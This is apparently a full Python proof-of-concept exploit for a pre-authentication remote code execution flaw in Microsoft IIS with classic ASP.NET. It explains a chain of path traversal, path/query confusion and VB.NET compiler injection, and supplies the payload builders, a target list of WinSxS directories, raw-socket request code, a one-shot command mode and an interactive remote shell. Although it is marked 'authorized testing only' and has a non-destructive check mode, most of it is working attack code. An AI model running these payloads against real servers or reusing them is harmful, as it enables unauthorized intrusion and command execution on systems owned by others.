#!/usr/bin/env python3
"""
NemesIIS (CVE-2026-142748) proof-of-concept
===========================================
Pre-authentication RCE in IIS + classic ASP.NET (.NET Framework). A single
crafted GET request against a stock IIS site compiles attacker-controlled
VB.NET, which runs in the page's Shared Sub New (static constructor).

Modes (mutually exclusive):
  --check          vulnerability check only - reflects NEMESIIS-RCE:<hostname>
                   in the body and an X-NemesIIS: <nonce> response header,
                   proving code execution WITHOUT running any commands
  --cmd CMD        one-shot command execution, output reflected in the body
  --interactive    request-per-command pseudo-shell: read commands from stdin,
                   print output. Each command is a fresh process (new
                   compilation per request), so there is no cwd persistence.
  (no mode)        prints the help text - nothing is sent

Command transport: commands are either embedded in the URL (only when they
contain no NTFS-forbidden characters and stay under the UrlSegmentMaxLength
segment cap) or passed in an X-Cmd request header that the injected VB.NET
reads at runtime. The header transport removes the length and character
restrictions; use --via-header to force it.

--target is always required and may include a base path
(https://host/Citrix/StoreWeb): the payload is appended after it, so
applications hosted under virtual directories work. Use --traversal N when
the application root sits deep under the webroot.

WinSxS selection: the directory is auto-tried from the built-in list. Use
--id N to pick a built-in candidate directly (see --list), or --winsxs to
name one explicitly.

How the chain works (see the Searchlight/SlashAndGrab writeups for details):

  A. Legacy path traversal - with UseLegacyPathHandling enabled (default when
     targetFramework < 4.6.2), "..." collapses to "..". A path longer than
     259 chars skips IsSuspiciousPhysicalPath's strict check and falls back to
     one that only looks for "\\..", so the traversal slips through.
  B. Path/query confusion - the cookieless-session filter ((X(A))) rewrites
     the path with a stale query pointer, so "\\..\\.." data that HTTP.sys saw
     as query ends up in the path (PathInfo). The colon is smuggled past the
     invalid-character check the same way, and the 260-char URL cap is dodged.
  C. VB compiler injection - ASP.NET compiles the page as VB.NET and writes the
     (unescaped) physical file name into a #ExternalSource("...") pragma.
     Curly quotes (U+201C/U+201D) and U+2028 are legal in NTFS file names but
     are normalized to quote/newline by the VB compiler, so the filename
     closes the pragma and injects code. A #If P=0 ... #Const P=1 ... #EndIf
     guard keeps the surrounding generated source syntactically valid.

  The final path traverses to the ASP.NET Web Administration Tool's WinSxS
  copy of default.aspx (DCS-compressed, no Language directive -> compiled as
  VB). Shared Sub New runs during page type creation, before ASP.NET raises
  its "leading .." PathInfo exception. Everything runs as the IIS app pool
  identity (typically IIS APPPOOL\\DefaultAppPool).

Based on the public PoC by dinosn (github.com/dinosn/CVE-2026-142748) and the
command-execution technique of stevenyu113228/nemesiis-cve-2026-142748.

AUTHORIZED TESTING ONLY. Exit codes: 1 = execution confirmed,
0 = not confirmed (or help shown, nothing sent).
"""

import argparse
import hashlib
import os
import random
import re
import socket
import ssl
import string
import sys
import time
import uuid
from urllib.parse import urlsplit

# U+2028 LINE SEPARATOR: valid in Windows file names, read as a newline by the
# VB.NET compiler. U+201C / U+201D curly quotes are valid in file names too and
# act as string delimiters for VB - unlike the ASCII quote, which NTFS rejects.
LS = chr(0x2028)
LQ = chr(0x201C)
RQ = chr(0x201D)

MARKER_HEADER = "X-NemesIIS"   # marker-mode detection channel
CMD_HEADER = "X-Cmd"           # command transport for header mode
USER_AGENT = "nemesiis-cve-2026-142748-poc"

# Characters NTFS rejects in file names. A command embedded in the URL ends up
# in the physical file name, so any of these (plus the 255-byte segment limit)
# forces the X-Cmd header transport.
NTFS_FORBIDDEN = set('<>:"/\\|?*')

# ------------------------------------------------------------ console colors

COLOR = True
_CODES = {
    "reset": "\033[0m", "bold": "\033[1m", "dim": "\033[2m",
    "red": "\033[31m", "green": "\033[32m", "yellow": "\033[33m",
    "cyan": "\033[36m",
    "br_red": "\033[91m", "br_green": "\033[92m", "br_yellow": "\033[93m",
    "br_cyan": "\033[96m", "br_magenta": "\033[95m",
}


def _setup_color():
    """ANSI colors only on an interactive terminal (piped output stays clean)."""
    global COLOR
    if not sys.stdout.isatty():
        COLOR = False
        return
    if os.name == "nt":
        os.system("")  # enable VT processing on legacy Windows consoles


def c(text, *styles):
    if not COLOR:
        return text
    return "".join(_CODES.get(s, "") for s in styles) + text + _CODES["reset"]


def status_line(status):
    if status is None:
        return c("status=NO RESPONSE", "bold", "br_red")
    style = ("br_green" if 200 <= status < 300
             else "br_yellow" if 300 <= status < 500
             else "br_red")
    return c("status=%s" % status, "bold", style)


def print_banner():
    print(c("=" * 62, "br_red"))
    print(c("  NemesIIS PoC  ·  CVE-2026-142748", "bold", "br_red"))
    print(c("  pre-auth RCE in IIS + classic ASP.NET", "dim"))
    print(c("  authorized testing only", "dim"))
    print(c("=" * 62, "br_red"))


_setup_color()

# WinSxS copies of the ASP.NET Web Administration Tool default.aspx. The
# directory name varies with the .NET Framework build; enumerate the target
# with `dir C:\Windows\WinSxS\*aspnet_webadmin*` and pass --winsxs if none of
# the built-ins match.
WINSXS_DIRS = (
    # Windows Server 2019 / 2016 in-box .NET (tested on eval VMs)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  # 2019, 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  # 2016, 4.6.2
    # Windows Server 2022 in-box .NET 4.8 (lab tested)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    # Windows Server 2025 in-box 4.8.1 (eval VM; also Windows 11 LTSC 2024)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    # Windows 11 in-box 4.8.1 (name from the Searchlight writeup)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    # Offline installers on Windows 10 / Server 2016+ (untested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",   # 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",  # 4.6.2
    # Offline installers on Windows 8.1 / Server 2012 R2 (untested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",  # 4.6.2
    # Offline installers on Windows 8 / Server 2012 (untested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",  # 4.6.2
)


# ---------------------------------------------------------------- payloads

def enc(s):
    """Percent-encode only what must be encoded, keeping the URL segment short."""
    out = []
    for ch in s:
        if ch == LQ:
            out.append("%E2%80%9C")
        elif ch == RQ:
            out.append("%E2%80%9D")
        elif ch == LS:
            out.append("%E2%80%A8")
        elif ch == " ":
            out.append("%20")
        elif ch == "#":
            out.append("%23")
        elif ch == "%":
            out.append("%25")
        elif ch == "?":
            out.append("%3F")
        elif ch == "&":
            out.append("%26")
        elif ord(ch) < 128:
            out.append(ch)
        else:
            out.append("%%%02X" % ord(ch))
    return "".join(out)


def _wrap(body_lines):
    """Wrap injected statements in the #ExternalSource breakout. The VB block
    replaces the file name inside #ExternalSource("<name>",1):

      ":<RQ>,1)"        -> closes the pragma string, supplies the ",1)"
      "#If P=0"         -> compiler skips the rest of the original class body,
                           so our End Sub / Shared Sub New / Sub R injections
                           keep the generated file valid
      "#Const P=1" ... "#EndIf" -> the real file name continues after the pragma
    """
    return [":" + RQ + ",1)", "#If P=0", "End Sub", "Shared Sub New",
            "Dim r=HttpContext.Current.Response"] + body_lines + [
            "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", "'"]


def payload_marker(nonce):
    """Reflect NEMESIIS-RCE:<hostname> in the body and the nonce in a header.
    The marker is split across two Write() calls so an error page that merely
    echoes the request URL can never reproduce it."""
    body = [
        "r.Write(" + LQ + "NEMESIIS-R" + RQ + ")",
        "r.Write(" + LQ + "CE:" + RQ + ")",
        "r.Write(System.Environment.MachineName)",
        "r.Headers(" + LQ + MARKER_HEADER + RQ + ")=" + LQ + nonce + RQ,
        "r.Flush",
        "r.End",
    ]
    return _wrap(body)


def payload_exec(cmd=None):
    """Run a command with WScript.Shell and reflect stdout into the response
    body. cmd=None -> the command comes from the X-Cmd request header at
    runtime (no length or character restrictions). Kept compact: the whole
    decoded segment must stay under UrlSegmentMaxLength (~260 chars)."""
    src = LQ + "X-Cmd" + RQ if cmd is None else LQ + cmd + RQ
    cmd_expr = (("HttpContext.Current.Request.Headers(" + LQ + "X-Cmd" + RQ + ")")
                if cmd is None else src)
    body = [
        "Dim o=CreateObject(" + LQ + "WScript.Shell" + RQ + ").Exec(" + cmd_expr + ")",
        "r.Write(o.StdOut.ReadAll()):r.End",
    ]
    return _wrap(body)


def rand_uniq(length=6):
    """Random path padding. Shared Sub New runs once per compiled page, so every
    request needs a fresh virtual path to force a recompile."""
    return "".join(random.choices(string.ascii_letters, k=length))


def build_path(winsxs_dir, uniq, lines, traversal=8):
    """Craft the malicious request path for one WinSxS directory name.

    Layout: /(X(A))/ <uniq> <VB lines joined by U+2028> /.../ x N
            /Windows/WinSxS/<dir>/default.aspx/ <s padding> /..?<\\.. x14>?x

    traversal: number of "/..." segments. Each collapses to "..", so 8 climbs
    from a webroot up to ~6 levels deep (e.g. C:\\inetpub\\wwwroot\\a\\b) to the
    drive root; raise it for applications nested deeper.
    """
    return ("/(X(A))/" + uniq + enc(LS.join(lines))
            + "/..." * traversal + "/Windows/WinSxS/" + winsxs_dir
            + "/default.aspx/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x")


# ------------------------------------------------------------------ network

def build_request(target, path, extra_headers=()):
    """Parse the target URL and return (host, port, tls, raw_http_bytes).
    A base path in the URL (e.g. https://host/Citrix/StoreWeb) is prefixed to
    the payload path, so apps hosted under virtual directories work too."""
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("target must be an http(s) URL, e.g. https://iis.example.com")
    tls = parts.scheme == "https"
    base = parts.path.rstrip("/")
    request_path = base + path if base else path
    lines = ["GET " + request_path + " HTTP/1.1",
             "Host: " + parts.netloc,
             "User-Agent: " + USER_AGENT,
             "Accept: */*",
             "Connection: close"]
    lines += [h for h in extra_headers]
    request = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1")
    return parts.hostname, parts.port or (443 if tls else 80), tls, request


def send(host, port, tls, request, timeout, insecure):
    """Raw-socket send/recv - avoids any client-side URL normalization."""
    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if tls:
            context = ssl.create_default_context()
            if insecure:
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
            sock = context.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(request)
        chunks = []
        while True:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks)
    finally:
        sock.close()


def dechunk(body):
    """Strip chunked transfer-encoding framing (IIS 7.5+ uses it by default)."""
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body  # not chunked; hand it back untouched
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


def request_once(host, port, tls, request, timeout, insecure, verbose):
    """Send one request. Returns (status_int_or_None, head_bytes, body_bytes).
    Verbose prints the actual request, a one-line response summary, notable
    headers, and the body only when it is interesting."""
    response = send(host, port, tls, request, timeout, insecure)
    head, _, body = response.partition(b"\r\n\r\n")
    match = re.match(rb"HTTP/\S+\s+(\d{3})", head.split(b"\r\n", 1)[0])
    status = int(match.group(1)) if match else None
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    if verbose:
        print(c(">>> " + request.split(b"\r\n", 1)[0].decode("latin-1", "replace"),
                "br_cyan"))
        print(c("<-- " + head.split(b"\r\n", 1)[0].decode("latin-1", "replace")
                + "  (%d bytes)" % len(body), "dim"))
        for line in head.split(b"\r\n")[1:]:
            text = line.decode("latin-1", "replace")
            low = text.lower()
            if low.startswith(("x-nemesiis", "x-aspnet-version", "x-powered-by")):
                print(c("    " + text, "br_green" if low.startswith("x-nemesiis")
                        else "dim"))
        if status not in (404, None) and body:
            print(c("    body: " + repr(body[:400]), "dim"))
    return status, head, body


def check_marker(head, body, nonce):
    """Return a human-readable proof string when a marker proves execution,
    else None."""
    found = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", body)
    if found:
        return ("the server ran our injected code and sent back its hostname: "
                + found.group(1).decode("latin-1"))
    if nonce and re.search(rb"(?im)^x-nemesiis:[ \t]*" + nonce.encode("ascii")
                           + rb"[ \t]*\r?$", head):
        return "the X-NemesIIS response header carried the nonce we sent"
    return None


# -------------------------------------------------------------- transports

def clean_header_value(value):
    """Header values may not contain CR/LF and must be latin-1 encodable."""
    cleaned = "".join(ch for ch in value
                      if ch not in "\r\n" and (ch == "\t" or 32 <= ord(ch) < 256))
    if cleaned != value:
        print("note: command sanitized for the X-Cmd header transport")
    if not cleaned.strip():
        raise SystemExit("command is empty after sanitizing")
    return cleaned


def pick_transport(cmd):
    """Choose URL embedding vs the X-Cmd header for a command.
    UrlSegmentMaxLength caps a decoded segment around 260 characters (the
    lab-validated upstream payloads run at 232-236), so stay under 250."""
    if any(ch in NTFS_FORBIDDEN for ch in cmd):
        return "header"
    decoded_len = len(LS.join(payload_exec(cmd))) + 6  # + uniq padding
    if decoded_len > 250:
        return "header"
    return "url"


def exec_cmd_once(args, winsxs_dir, cmd, via_header):
    """Send one command-execution request. Returns
    (status, head, body, transport) - all None/empty in dry-run."""
    if via_header == "auto":
        transport = pick_transport(cmd)
    else:
        transport = via_header
    if transport == "url":
        lines = payload_exec(cmd)
        extra = ()
    else:
        lines = payload_exec(None)
        extra = (CMD_HEADER + ": " + clean_header_value(cmd),)
    path = build_path(winsxs_dir, rand_uniq(), lines, args.traversal)
    host, port, tls, request = build_request(args.target, path, extra)
    if args.dry_run:
        print(request.split(b"\r\n", 1)[0].decode("latin-1"))
        for header in extra:
            print(c("HEADER: " + header, "br_cyan"))
        print("request_sha256=" + hashlib.sha256(request).hexdigest())
        return None, b"", b"", transport
    status, head, body = request_once(host, port, tls, request,
                                      args.timeout, args.insecure, args.verbose)
    return status, head, body, transport


# -------------------------------------------------------------------- modes

def marker_mode(args, candidates, nonce):
    vulnerable, rejects = False, 0
    if args.verbose:
        print(c("[*] target=" + args.target + "  (" + str(len(candidates))
                + " WinSxS candidates)", "br_cyan"))
    for attempt_no, name in enumerate(candidates, 1):
        path = build_path(name, rand_uniq(), payload_marker(nonce), args.traversal)
        host, port, tls, request = build_request(args.target, path)
        if args.dry_run:
            print(request.split(b"\r\n", 1)[0].decode("latin-1"))
            print("request_sha256=" + hashlib.sha256(request).hexdigest())
            continue
        if args.verbose:
            print(c("[*] attempt %d/%d: winsxs=%s"
                    % (attempt_no, len(candidates), name), "br_cyan"))
        else:
            tag = ("[id %d] " % (WINSXS_DIRS.index(name) + 1)) \
                if name in WINSXS_DIRS else ""
            print(c(tag, "dim") + c("checking %s ..." % name, "br_cyan"),
                  end=" ", flush=True)
        started = time.monotonic()
        try:
            status, head, body = request_once(host, port, tls, request,
                                              args.timeout, args.insecure, args.verbose)
        except OSError as error:
            if args.verbose:
                print(c("[!] error=" + str(error), "bold", "br_red"))
            else:
                print(c("error (%s)" % error, "bold", "br_red"))
            continue
        proof = check_marker(head, body, nonce)
        if proof:
            if not args.verbose:
                print(c("VULNERABLE", "bold", "br_green"))
            print(c("[+] TARGET IS VULNERABLE - pre-auth code execution confirmed",
                    "bold", "br_green"))
            print(c("    proof: " + proof, "br_green"))
            vulnerable = True
            break
        if not args.verbose:
            print(c("not vulnerable (%s)"
                    % (status if status is not None else "no response"), "dim"))
        if status == 500 and time.monotonic() - started >= 0.25 and args.verbose:
            print(c("note: 500 after %.1f s is long enough for a compilation. The page "
                    "compiled but the injected VB.NET did not run: the application may "
                    "compile pages as C# (defaultLanguage=\"c#\")."
                    % (time.monotonic() - started), "br_yellow"))
        rejects = rejects + 1 if status == 400 else 0
        if rejects >= 2:
            if args.verbose:
                print(c("stopped: 400 on two names in a row - a patched build rejects "
                        "the request itself regardless of directory name",
                        "bold", "br_red"))
            break
    return vulnerable


def cmd_mode(args, candidates):
    rejects = 0
    for name in candidates:
        outcome = None
        status = None
        if not args.verbose and not args.dry_run:
            tag = ("[id %d] " % (WINSXS_DIRS.index(name) + 1)) \
                if name in WINSXS_DIRS else ""
            print(c(tag, "dim") + c("checking %s ..." % name, "br_cyan"),
                  end=" ", flush=True)
        for attempt in range(3):  # 500 = recompile collision; retry with fresh padding
            try:
                status, head, body, transport = exec_cmd_once(args, name, args.cmd,
                                                              args.via_header)
            except OSError as error:
                if not args.verbose and not args.dry_run:
                    print(c("error (%s)" % error, "bold", "br_red"))
                outcome = False
                break
            if args.dry_run:
                break  # request printed once per candidate
            if args.verbose:
                print(c("[*] winsxs=%s transport=%s" % (name, transport), "br_cyan"))
            if status == 200:
                if not args.verbose:
                    print(c("OK", "bold", "br_green"))
                text = body.decode("latin-1", "replace").strip()
                print(text if text else c("[no output]", "dim"))
                outcome = True
                break
            if status == 500:
                continue
            outcome = False
            break
        if args.dry_run:
            break
        if outcome is True:
            return True
        if not args.verbose:
            print(c("failed (%s)"
                    % (status if status is not None else "no response"), "dim"))
        if status == 400:
            rejects += 1
            if rejects >= 2:
                if args.verbose:
                    print(c("stopped: 400 on two names in a row - target appears patched",
                            "bold", "br_red"))
                break
    return False


def interactive_mode(args, candidates):
    print_banner()
    rejects = 0
    working = None
    print(c("[*] probing for a usable WinSxS directory (runs: whoami)...", "br_cyan"))
    for name in candidates:
        try:
            status, head, body, transport = exec_cmd_once(args, name, "whoami", "auto")
        except OSError as error:
            print(c("[!] error: " + str(error), "bold", "br_red"))
            return False
        if args.dry_run:
            break
        if status == 200 and body.strip():
            working = name
            print(c("[+] using winsxs=" + name, "bold", "br_green"))
            break
        if args.verbose:
            print(c("[-] winsxs=%s transport=%s %s"
                    % (name, transport, status_line(status)), "br_red"))
        if status == 400:
            rejects += 1
            if rejects >= 2:
                print(c("[!] target appears patched (400 on every request)",
                        "bold", "br_red"))
                return False
    if args.dry_run:
        print("dry-run: probe request shown, nothing sent")
        return False
    if not working:
        print(c("[!] no usable WinSxS directory found - check the prerequisites in the "
                "README (legacy path handling, default cookieless filter, VB language, "
                "or supply the right name with --winsxs)", "bold", "br_red"))
        return False
    print(c("[+] REMOTE SHELL ESTABLISHED - " + args.target
            + " (winsxs=" + working + ")", "bold", "br_green"))
    print(c("[*] local console controls: .help, .target, .verbose, .exit "
            "(or exit/quit)", "br_cyan"))
    prompt = c("nemesiis@remote", "bold", "br_cyan") + c("> ", "bold") + " "
    while True:
        try:
            cmd = input(prompt).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            break
        if cmd.lower() in ("exit", "quit", ".exit"):
            break
        if cmd == ".help":
            print(c("  local controls:", "bold")
                  + " .help  .target  .verbose (toggle)  .exit")
            print(c("  example commands:", "bold"))
            for ex in ("whoami", "hostname", "ipconfig /all",
                       "cmd /c dir C:\\Windows",
                       "cmd /c type C:\\Windows\\win.ini",
                       "cmd /c net user", "cmd /c systeminfo"):
                print("    " + c(ex, "br_cyan"))
            print(c("  cmd builtins (dir, type, set, del, copy, echo...) need the",
                    "dim"))
            print(c("  'cmd /c' prefix. Each command is a fresh process on the",
                    "dim"))
            print(c("  target - no cwd persistence; 'exit' leaves the server-side",
                    "dim"))
            print(c("  compilations behind.", "dim"))
            continue
        if cmd == ".target":
            print(c("  target=" + args.target + " winsxs=" + working, "br_cyan"))
            continue
        if cmd == ".verbose":
            args.verbose = not args.verbose
            print(c("  verbose=" + ("on" if args.verbose else "off"), "br_cyan"))
            continue
        if not cmd:
            continue
        for attempt in range(3):
            try:
                status, head, body, transport = exec_cmd_once(args, working, cmd, "auto")
            except OSError as error:
                print(c("[!] error: " + str(error), "bold", "br_red"))
                return True
            if status == 200:
                text = body.decode("latin-1", "replace").rstrip()
                print(text if text else c("[no output]", "dim"))
                break
            if status == 500:
                continue
            print(c("[!] status=%s" % status, "bold", "br_red"))
            break
        else:
            print(c("[!] 500 x3: page compiled but injected VB did not run. If the "
                    "command is a cmd builtin (dir, type, set, del...), prefix it "
                    "with 'cmd /c'. Otherwise the app may compile pages as C# "
                    "(defaultLanguage=\"c#\").", "bold", "br_red"))
    return True


def main():
    parser = argparse.ArgumentParser(
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description="NemesIIS (CVE-2026-142748) PoC: pre-auth RCE in IIS + ASP.NET "
                    "Framework via one crafted GET request. Run --check first to "
                    "verify the target without running commands; then --cmd or "
                    "--interactive. Authorized testing only.",
        epilog=(c("examples:", "bold") + "\n"
                "  " + c("%(prog)s --target http://127.0.0.1:8080 --check", "br_cyan")
                + c("         # is the target vulnerable?", "dim") + "\n"
                "  " + c("%(prog)s --target http://127.0.0.1:8080 --cmd whoami", "br_cyan")
                + c("    # run one command", "dim") + "\n"
                "  " + c("%(prog)s --target http://127.0.0.1:8080 --interactive", "br_cyan")
                + c("   # shell loop: type commands, 'exit' quits", "dim")))
    parser.add_argument("--target",
                        help="base URL of the IIS site, e.g. https://iis.example.com "
                             "(required for --check/--cmd/--interactive)")
    parser.add_argument("--winsxs", action="append",
                        help="WinSxS directory name holding default.aspx; "
                             "repeatable, replaces the built-in list")
    parser.add_argument("--id", type=int, metavar="N",
                        help="use built-in WinSxS candidate N only (see --list)")
    parser.add_argument("--list", action="store_true",
                        help="show the numbered WinSxS candidates and exit "
                             "(nothing is sent)")
    parser.add_argument("--traversal", type=int, default=8,
                        help="number of '/...' traversal segments (default 8; raise "
                             "for apps nested deeper under the webroot)")
    parser.add_argument("--nonce",
                        help="--check mode: 8 lowercase hex digits for the injected "
                             "X-NemesIIS header (default: random)")
    parser.add_argument("--timeout", type=float, default=15.0,
                        help="socket timeout in seconds (default 15)")
    parser.add_argument("--insecure", action="store_true",
                        help="skip TLS certificate verification")
    parser.add_argument("--dry-run", action="store_true",
                        help="print the crafted requests without sending anything")
    parser.add_argument("--verbose", action="store_true",
                        help="full play-by-play: every request sent and the "
                             "response status, notable headers and body")
    parser.add_argument("--via-header", choices=("auto", "url", "header"),
                        default="auto",
                        help="command transport for --cmd/--interactive (default auto: "
                             "URL-embed when possible, else the X-Cmd header)")
    group = parser.add_mutually_exclusive_group()
    group.add_argument("--check", action="store_true",
                       help="marker check only: proves code execution, runs nothing")
    group.add_argument("--cmd", metavar="CMD",
                       help="run one command, output reflected in the response body")
    group.add_argument("--interactive", action="store_true",
                       help="request-per-command pseudo-shell loop on stdin")
    args = parser.parse_args()

    if args.nonce is not None and not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        parser.error("--nonce must be 8 lowercase hex digits")
    nonce = args.nonce or uuid.uuid4().hex[:8]

    if args.list:
        print(c("built-in WinSxS candidates:", "bold"))
        for index, name in enumerate(WINSXS_DIRS, 1):
            print(c("  %2d  " % index, "br_cyan") + name)
        sys.exit(0)

    if not args.target:
        if args.check or args.cmd or args.interactive:
            parser.error("--target is required (the URL of the IIS site)")
        print_banner()
        print()
        parser.print_help()
        sys.exit(0)

    if args.winsxs and args.id:
        parser.error("--winsxs and --id are mutually exclusive")
    if args.id:
        if not 1 <= args.id <= len(WINSXS_DIRS):
            parser.error("--id must be 1..%d (see --list)" % len(WINSXS_DIRS))
        candidates = [WINSXS_DIRS[args.id - 1]]
    else:
        candidates = list(args.winsxs or WINSXS_DIRS)

    if args.cmd:
        ok = cmd_mode(args, candidates)
    elif args.interactive:
        ok = interactive_mode(args, candidates)
    else:
        ok = marker_mode(args, candidates, nonce)

    if args.dry_run:
        print("dry-run: requests shown, nothing sent")
        sys.exit(0)
    if not ok:
        print(c("[-] NOT VULNERABLE - no code execution observed (patched build, or "
                "prerequisites unmet - see README)", "bold", "br_red"))
    sys.exit(1 if ok else 0)


if __name__ == "__main__":
    main()
